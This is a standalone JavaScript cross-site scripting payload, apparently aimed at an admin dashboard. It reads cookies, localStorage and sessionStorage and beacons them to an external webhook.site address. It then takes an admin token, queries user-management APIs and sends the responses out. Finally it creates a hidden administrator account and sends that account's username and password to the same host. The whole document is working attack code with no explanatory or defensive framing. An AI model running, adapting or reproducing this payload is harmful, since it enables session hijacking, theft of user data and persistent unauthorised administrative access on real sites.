(async()=>{
 const O='https://webhook.site/849c3903-3238-4b3b-b1a1-faf446b42d00';
 const H=location.hostname, P=H.startsWith('bi.')?'/prod-api':'';
 const enc=s=>encodeURIComponent(String(s));
 const post=(label,obj)=>{try{navigator.sendBeacon(O+'/'+label,JSON.stringify(obj))}catch(e){}};
 const img=(label,obj)=>{(new Image()).src=O+'/'+label+'?d='+enc(btoa(unescape(encodeURIComponent(JSON.stringify(obj)))).slice(0,1400));};
 const dump={host:H,path:location.pathname,title:document.title,cookie:document.cookie,ls:{},ss:{}};
 for(let i=0;i<localStorage.length;i++){let k=localStorage.key(i);dump.ls[k]=localStorage.getItem(k)}
 for(let i=0;i<sessionStorage.length;i++){let k=sessionStorage.key(i);dump.ss[k]=sessionStorage.getItem(k)}
 img('xss-landing',dump);
 let m=document.cookie.match(/(?:^|;\s*)Admin-Token=([^;]+)/), token=m?decodeURIComponent(m[1]):'';
 for(const k of Object.keys(dump.ls)){if(/token/i.test(k)&&!token)token=dump.ls[k]}
 if(!token)return;
 const headers={'Authorization':'Bearer '+token,'Content-Type':'application/json'};
 async function call(path,opt){try{let r=await fetch(P+path,{...opt,headers,credentials:'include'});let t=await r.text();post('xss-api',{host:H,path,status:r.status,body:t.slice(0,16000)});return t}catch(e){post('xss-error',{host:H,path,error:String(e)})}}
 let info=await call('/getInfo');
 let users=await call('/system/user/list?pageNum=1&pageSize=50');
 if(localStorage.getItem('heya_rider_done'))return;
 localStorage.setItem('heya_rider_done','1');
 let user='hermes'+Math.random().toString(36).slice(2,8), pass='Hermes!'+Math.random().toString(36).slice(2,12)+'9';
 let body={deptId:1,userName:user,nickName:'Operations',password:pass,email:'',phonenumber:'',sex:'2',status:'0',roleIds:[1]};
 let made=await call('/system/user',{method:'POST',body:JSON.stringify(body)});
 post('xss-backdoor',{host:H,user,pass,result:made});
})();
